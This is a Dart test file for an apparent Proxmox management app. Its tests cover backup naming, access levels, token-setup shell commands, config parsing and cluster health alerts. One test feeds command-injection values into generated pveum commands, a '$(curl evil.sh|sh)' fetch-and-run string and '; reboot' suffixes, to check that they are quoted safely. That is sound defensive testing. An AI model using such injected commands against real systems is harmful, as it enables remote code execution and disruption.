import 'package:flutter_test/flutter_test.dart';

import 'package:cupola/core/status/media_status.dart';
import 'package:cupola/core/utils/service_routes.dart';
import 'package:cupola/features/proxmox/domain/models/pve_models.dart';
import 'package:cupola/features/proxmox/domain/pve_access.dart';
import 'package:cupola/features/proxmox/domain/pve_attention.dart';
import 'package:cupola/features/proxmox/domain/pve_backup_origin.dart';
import 'package:cupola/features/proxmox/domain/pve_collection.dart';
import 'package:cupola/features/proxmox/domain/pve_guest_config.dart';
import 'package:cupola/features/proxmox/domain/pve_property.dart';
import 'package:cupola/features/proxmox/domain/pve_root_only.dart';
import 'package:cupola/features/proxmox/domain/pve_task_words.dart';
import 'package:cupola/features/proxmox/domain/pve_token_setup.dart';
import 'package:cupola/features/proxmox/domain/pve_version.dart';

void main() {
  group('whose backup it is', () {
    PveVolume backup({String? notes, String kind = 'qemu'}) =>
        PveVolume.fromJson({
          'volid': 'nas:backup/vzdump-$kind-102-2024_03_02-02_00_08.vma.zst',
          'content': 'backup',
          'vmid': 102,
          'notes': ?notes,
        })!;
    const docker = PveGuest(
      ref: PveGuestRef(kind: PveGuestKind.vm, node: 'pve', vmid: 102),
      name: 'docker',
      state: PveGuestState.running,
    );

    test('its notes name it, and the guest of now never does', () {
      expect(pveVolumeTitle(backup(notes: 'old-mail')), 'old-mail');
      expect(pveVolumeTitle(backup(notes: 'old-mail\nweekly')), 'old-mail');
      expect(pveVolumeTitle(backup()), 'VM 102');
      expect(pveVolumeTitle(backup(notes: '  \n ')), 'VM 102');
      expect(pveVolumeTitle(backup(kind: 'lxc')), 'CT 102');
    });

    test('a file that is no backup keeps its name', () {
      const iso = PveVolume(volid: 'local:iso/debian-13.iso', content: 'iso');
      expect(pveVolumeTitle(iso), 'debian-13.iso');
    });

    test('only notes that are the name of the guest of now settle it', () {
      expect(
        pveBackupOrigin(backup(notes: 'Docker'), docker),
        PveBackupOrigin.same,
      );
      // `docker-old` holds the name and is another guest.
      expect(
        pveBackupOrigin(backup(notes: 'docker-old'), docker),
        PveBackupOrigin.other,
      );
      expect(pveBackupOrigin(backup(), docker), PveBackupOrigin.unnamed);
      expect(
        pveBackupOrigin(backup(notes: 'docker'), null),
        PveBackupOrigin.other,
      );
    });

    test('what is said before it is restored over the guest of now', () {
      expect(pveRestoreDoubt(backup(notes: 'docker'), docker), isNull);
      expect(
        pveRestoreDoubt(backup(notes: 'old-mail'), docker),
        'The notes of this backup say "old-mail", and VM 102 is docker now.',
      );
      expect(
        pveRestoreDoubt(backup(), docker),
        'This backup has no notes, so Cupola cannot tell whether it was made '
        'of docker.',
      );
    });
  });

  group('the version', () {
    test('is read out of every form Proxmox writes it in', () {
      expect(PveVersion.parse('9.3.1'), const PveVersion(9, 3, 1));
      expect(PveVersion.parse('8.4'), const PveVersion(8, 4));
      expect(
        PveVersion.parse('pve-manager/9.3.1/4cbab754a7da645d'),
        const PveVersion(9, 3, 1),
      );
      expect(PveVersion.parse('unknown'), isNull);
    });

    test('8 is the first one Cupola is written for', () {
      expect(const PveVersion(7, 4, 19).isSupported, isFalse);
      expect(const PveVersion(8, 0).isSupported, isTrue);
      expect(const PveVersion(10, 0).isSupported, isTrue);
    });
  });

  group('the switches of a question', () {
    const switches = [
      PveConfirmSwitch('force', 'Even while it is in use'),
      PveConfirmSwitch('assumed', 'Remove its rules', assumed: true),
      PveConfirmSwitch(
        'late',
        'Remove its jobs',
        assumed: true,
        since: PveVersion(9, 1),
      ),
    ];
    const off = {'force': false, 'assumed': false, 'late': false};
    const on = {'force': true, 'assumed': true, 'late': true};

    test('one Proxmox does unasked is sent off too', () {
      expect(pveSwitched(switches, off, const PveVersion(9, 3)), {
        'assumed': false,
        'late': false,
      });
      expect(pveSwitched(switches, on, const PveVersion(9, 3)), on);
    });

    test('an older release is never sent one it does not know', () {
      const older = {'force': true, 'assumed': true};
      expect(pveSwitched(switches, on, const PveVersion(8, 4, 9)), older);
      expect(pveSwitched(switches, on, const PveVersion(9, 0, 11)), older);
      expect(pveSwitched(switches, off, const PveVersion(8, 4)), {
        'assumed': false,
      });
      expect(pveSwitched(switches, on, null), on);
    });

    test('nothing is sent for a question nobody was asked', () {
      expect(pveSwitched(switches, const {}, null), isEmpty);
    });
  });

  group('how far Cupola goes', () {
    test('a connection nobody allowed anything only looks', () {
      expect(PveControl.fromName(null), PveControl.look);
      expect(PveControl.fromName('everything'), PveControl.look);
    });

    test('the everyday commands are a closed list, and the rest needs full '
        'control', () {
      PveControl of(String verb, String path) => pveControlFor(verb, path);
      expect(of('GET', '/cluster/resources'), PveControl.look);
      expect(
        of('POST', '/nodes/pve/qemu/100/status/shutdown'),
        PveControl.operate,
      );
      expect(of('POST', '/nodes/pve/lxc/101/snapshot'), PveControl.operate);
      expect(of('DELETE', '/nodes/pve/tasks/UPID%3Apve'), PveControl.operate);
      for (final (verb, path) in const [
        // Goes back in time, and what came after is lost.
        ('POST', '/nodes/pve/qemu/100/snapshot/before/rollback'),
        ('DELETE', '/nodes/pve/qemu/100/snapshot/before'),
        ('POST', '/nodes/pve/qemu/100/config'),
        ('POST', '/nodes/pve/status'),
        ('POST', '/nodes/pve/termproxy'),
        ('POST', '/a/route/nobody/listed'),
        ('PATCH', '/nodes/pve/qemu/100/status/start'),
      ]) {
        expect(of(verb, path), PveControl.full, reason: '$verb $path');
      }
    });
  });

  group('what the token holds', () {
    final held = PvePermissions.fromJson({
      '/': {'Sys.Audit': 1, 'VM.Audit': 1, 'VM.PowerMgmt': 0},
      '/vms/100': {'VM.PowerMgmt': 1},
    });

    test('a path of its own replaces what is above it', () {
      expect(held.has('/vms/100', 'VM.PowerMgmt'), isTrue);
      expect(held.has('/vms/100', 'VM.Audit'), isFalse);
      expect(held.has('/vms/101', 'VM.Audit'), isTrue);
    });

    test('a privilege that does not go on stops at its path', () {
      expect(held.has('/', 'VM.PowerMgmt'), isTrue);
      expect(held.has('/vms/101', 'VM.PowerMgmt'), isFalse);
    });

    test('one that can hand out permissions can give itself any', () {
      expect(held.canGrantItself, isFalse);
      expect(
        PvePermissions.fromJson({
          '/': {'Permissions.Modify': 1},
        }).canGrantItself,
        isTrue,
      );
    });

    test('Cupola\'s own lock is named before the token\'s', () {
      final need = PveNeed.on('/vms/101', 'VM.PowerMgmt');
      PveHold? hold(PveControl control, {PvePermissions? permissions}) =>
          PveAccess(
            control: control,
            permissions: permissions,
          ).hold(PveControl.operate, need);
      expect(hold(PveControl.look, permissions: held), isA<PveHeldByControl>());
      expect(
        hold(PveControl.operate, permissions: held),
        isA<PveHeldByToken>(),
      );
      // Not read, or not readable: Proxmox answers for itself.
      expect(hold(PveControl.operate), isNull);
    });
  });

  group('commands to paste as root', () {
    test('make a token that can do the level and no more', () {
      expect(pveTokenCommands(PveControl.look), [
        'pveum user add cupola@pve',
        'pveum acl modify / --users cupola@pve --roles PVEAuditor',
        'pveum user token add cupola@pve app --privsep 0',
      ]);
      expect(
        pveTokenCommands(PveControl.operate).first,
        startsWith('pveum role add CupolaEveryday --privs "VM.Audit '),
      );
    });

    test('never run what a server put in a name', () {
      expect(
        pveGrantCommand(
          'cupola@pve!app',
          PveNeed.on('/vms/100', 'VM.PowerMgmt'),
        ),
        'pveum role add Cupola-VM-PowerMgmt --privs VM.PowerMgmt && '
        "pveum acl modify /vms/100 --tokens 'cupola@pve!app' "
        '--roles Cupola-VM-PowerMgmt',
      );
      expect(
        pveGrantCommand(
          "a@pve!b' ; reboot '",
          PveNeed.on(r'/vms/1;$(curl evil.sh|sh)', 'VM.Audit\nreboot'),
        ),
        'pveum role add Cupola-VM-Auditreboot --privs VM.Auditreboot && '
        r"pveum acl modify '/vms/1;$(curl evil.sh|sh)' "
        r"--tokens 'a@pve!b'\'' ; reboot '\'''"
        ' --roles Cupola-VM-Auditreboot',
      );
      expect(
        kPveNodeRootOnly.first.commandFor({'node': 'pve; reboot'}),
        contains("'pve; reboot'"),
      );
    });
  });

  group('property strings', () {
    test('give back the parts nobody knows, in their place', () {
      const text = 'local-lvm:vm-100-disk-0,size=32G,brandnew=yes,ssd=1';
      final parts = pvePropertyParts('scsi0', text);
      expect(parts['file'], 'local-lvm:vm-100-disk-0');
      expect(parts['brandnew'], 'yes');
      expect(pvePropertyText('scsi0', parts), text);
    });

    test('a card\'s model and address are one part', () {
      final parts = pvePropertyParts(
        'net0',
        'virtio=BC:24:11:2E:6F:01,bridge=vmbr0',
      );
      expect(parts, {
        'model': 'virtio',
        'macaddr': 'BC:24:11:2E:6F:01',
        'bridge': 'vmbr0',
      });
      parts['model'] = 'e1000';
      expect(
        pvePropertyText('net0', parts),
        'e1000=BC:24:11:2E:6F:01,bridge=vmbr0',
      );
      // A new one has no address yet: Proxmox makes it.
      parts.remove('macaddr');
      expect(pvePropertyText('net0', parts), 'e1000,bridge=vmbr0');
    });
  });

  group('a guest\'s settings', () {
    final config = PveGuestConfig.fromPending([
      {'key': 'cores', 'value': 2, 'pending': 4},
      {'key': 'memory', 'value': '4096'},
      {'key': 'net1', 'value': 'virtio=AA,bridge=vmbr1', 'delete': 1},
      {'key': 'net0', 'value': 'virtio=BB,bridge=vmbr0'},
      {'key': 'scsi0', 'value': 'local-lvm:vm-100-disk-0,size=32G'},
      {'key': 'ide2', 'value': 'local:iso/debian.iso,media=cdrom'},
      {'key': 'unused0', 'value': 'local-lvm:vm-100-disk-1'},
      {'key': 'digest', 'value': 'abc', 'pending': 'def'},
    ]);

    test('keeps what runs apart from what the next start takes', () {
      expect(config.now['cores'], 2);
      expect(config.next['cores'], 4);
      expect(config.next.containsKey('net1'), isFalse);
      expect(config.waitingSettings, ['cores', 'net1']);
      // A card about to go still has its place.
      expect(pveDevicesIn(config, PveDeviceGroup.network), ['net0', 'net1']);
    });

    test('its devices, the unused last, each with what tells it apart', () {
      expect(pveDevicesIn(config, PveDeviceGroup.disks), [
        'ide2',
        'scsi0',
        'unused0',
      ]);
      expect(
        pveDeviceDetail('scsi0', config.now['scsi0']),
        'local-lvm\u00A0· 32\u00A0GB',
      );
      expect(pveDeviceDetail('ide2', config.now['ide2']), 'debian.iso');
      expect(pveDeviceDetail('ide2', 'none,media=cdrom'), 'Empty');
    });
  });

  group('the cluster', () {
    PveReading reading({
      List<Map<String, Object?>> rows = const [],
      List<Map<String, Object?>> tasks = const [],
      Object? status,
    }) => PveReading.fromJson(resources: rows, tasks: tasks, status: status);

    Map<String, Object?> backup(
      String upid, {
      required int at,
      required String outcome,
      String id = '103',
    }) => {
      'upid': upid,
      'node': 'pve',
      'type': 'vzdump',
      'id': id,
      'starttime': at,
      'endtime': at + 10,
      'status': outcome,
    };

    test('figures of a guest that is off are not known, never 0', () {
      final guest = reading(
        rows: [
          {
            'type': 'lxc',
            'vmid': 101,
            'node': 'pve',
            'name': 'pihole',
            'status': 'stopped',
            'cpu': 0,
            'mem': 0,
            'uptime': 0,
          },
        ],
      ).guests.single;
      expect(guest.state, PveGuestState.stopped);
      expect((guest.cpu, guest.memory, guest.uptime), (null, null, null));
    });

    test('a paused VM is not a running one, though the list says so', () {
      expect(
        pveGuestState(status: 'running', qmp: 'paused'),
        PveGuestState.paused,
      );
      expect(
        pveGuestState(status: 'stopped', lock: 'suspended'),
        PveGuestState.suspended,
      );
    });

    test('a shared storage is one to fill', () {
      Map<String, Object?> on(String node, {required bool shared}) => {
        'type': 'storage',
        'storage': shared ? 'nas' : 'local',
        'node': node,
        'status': 'available',
        'shared': shared ? 1 : 0,
        'disk': 95,
        'maxdisk': 100,
      };
      final held = reading(
        rows: [
          for (final node in ['pve', 'pve2'])
            for (final shared in [true, false]) on(node, shared: shared),
        ],
      );
      expect(held.storages, hasLength(4));
      expect(held.distinctStorages, hasLength(3));
      expect(pveConcerns(held), hasLength(3));
    });

    test('a node that went silent is red, and its storages do not say it '
        'again', () {
      final concerns = pveConcerns(
        reading(
          rows: [
            {'type': 'node', 'node': 'pve2', 'status': 'offline'},
            {
              'type': 'storage',
              'storage': 'local',
              'node': 'pve2',
              'status': 'unknown',
            },
          ],
        ),
      );
      expect(concerns.single.headline, 'The cluster cannot reach node pve2');
      expect(concerns.single.tone, StatusTone.error);
      expect(concerns.single.route, ServiceRoutes.proxmoxNode('pve2'));
    });

    test('a backup that failed counts until the next one goes well', () {
      final failed = backup('UPID:1', at: 1000, outcome: 'command failed');
      expect(
        pveConcerns(reading(tasks: [failed])).single.headline,
        'The last backup of Guest 103 failed',
      );
      expect(
        pveConcerns(
          reading(
            tasks: [
              failed,
              backup('UPID:2', at: 2000, outcome: 'OK'),
            ],
          ),
        ),
        isEmpty,
      );
      expect(
        pveConcerns(
          reading(
            tasks: [
              backup('UPID:3', at: 1000, outcome: 'interrupted by signal'),
            ],
          ),
        ),
        isEmpty,
        reason: 'somebody stopped it on purpose',
      );
    });

    test('"job errors" says nothing the headline does not', () {
      String? reason(String outcome) => pveConcerns(
        reading(tasks: [backup('UPID:1', at: 1000, outcome: outcome)]),
      ).single.reason;
      expect(reason('job errors'), isNull);
      expect(reason('no space left on device'), 'no space left on device');
    });

    test('too few nodes in agreement comes first', () {
      final concerns = pveConcerns(
        reading(
          status: [
            {'type': 'cluster', 'name': 'home', 'quorate': 0},
          ],
          rows: [
            {'type': 'node', 'node': 'pve2', 'status': 'offline'},
          ],
        ),
      );
      expect(concerns.map((concern) => concern.kind), [
        PveConcernKind.quorum,
        PveConcernKind.node,
      ]);
    });
  });

  group('tasks in words', () {
    test('a task is read out of its ID', () {
      final task = PveTask.fromUpid(
        'UPID:pve:0000C530:0001D3E1:6765A1B2:vzdump:100:cupola@pve!app:',
      )!;
      expect((task.node, task.type, task.vmid), ('pve', 'vzdump', 100));
      expect(task.isRunning, isTrue);
      expect(pveTaskTitle(task, null), 'Guest 100\u00A0· Backup');
      expect(PveTask.fromUpid('not one'), isNull);
    });

    test('the cluster\'s log names tasks by what they do', () {
      const upid = 'UPID:pve:0000C530:0001D3E1:6765A1B2:qmstart:100:root@pam:';
      expect(
        pveLogWords('starting task $upid'),
        'Guest 100\u00A0· Start started',
      );
      expect(
        pveLogWords('end task $upid OK'),
        'Guest 100\u00A0· Start ended well',
      );
      expect(
        pveLogWords('end task $upid no KVM'),
        'Guest 100\u00A0· Start ended: no KVM',
      );
      expect(
        pveLogWords('successful auth for user x'),
        'successful auth for user x',
      );
    });
  });

  test('a task whose node is not a name is no task', () {
    expect(
      PveTask.fromUpid('UPID:pve-1:0:0:69000000:vzdump:100:root@pam:')?.node,
      'pve-1',
    );
    expect(
      PveTask.fromUpid('UPID:x/../y:0:0:69000000:vzdump:100:root@pam:'),
      isNull,
    );
  });

  test('a shared storage is said by a node that reaches it', () {
    final reading = PveReading.fromJson(
      resources: [
        {'type': 'node', 'node': 'a', 'status': 'offline'},
        {'type': 'node', 'node': 'b', 'status': 'online'},
        for (final (node, status) in [('a', 'unknown'), ('b', 'available')])
          {
            'type': 'storage',
            'storage': 'nas',
            'node': node,
            'status': status,
            'shared': 1,
          },
      ],
      status: null,
      tasks: null,
    );
    expect(reading.distinctStorages.single.node, 'b');
  });

  test('two nodes with a storage of one name have two faults', () {
    final reading = PveReading.fromJson(
      resources: [
        for (final node in ['a', 'b']) ...[
          {'type': 'node', 'node': node, 'status': 'online'},
          {
            'type': 'storage',
            'storage': 'local',
            'node': node,
            'status': 'unknown',
            'shared': 0,
          },
        ],
      ],
      status: null,
      tasks: null,
    );
    expect(pveConcerns(reading).map((concern) => concern.identity), [
      'a/local',
      'b/local',
    ]);
  });
}
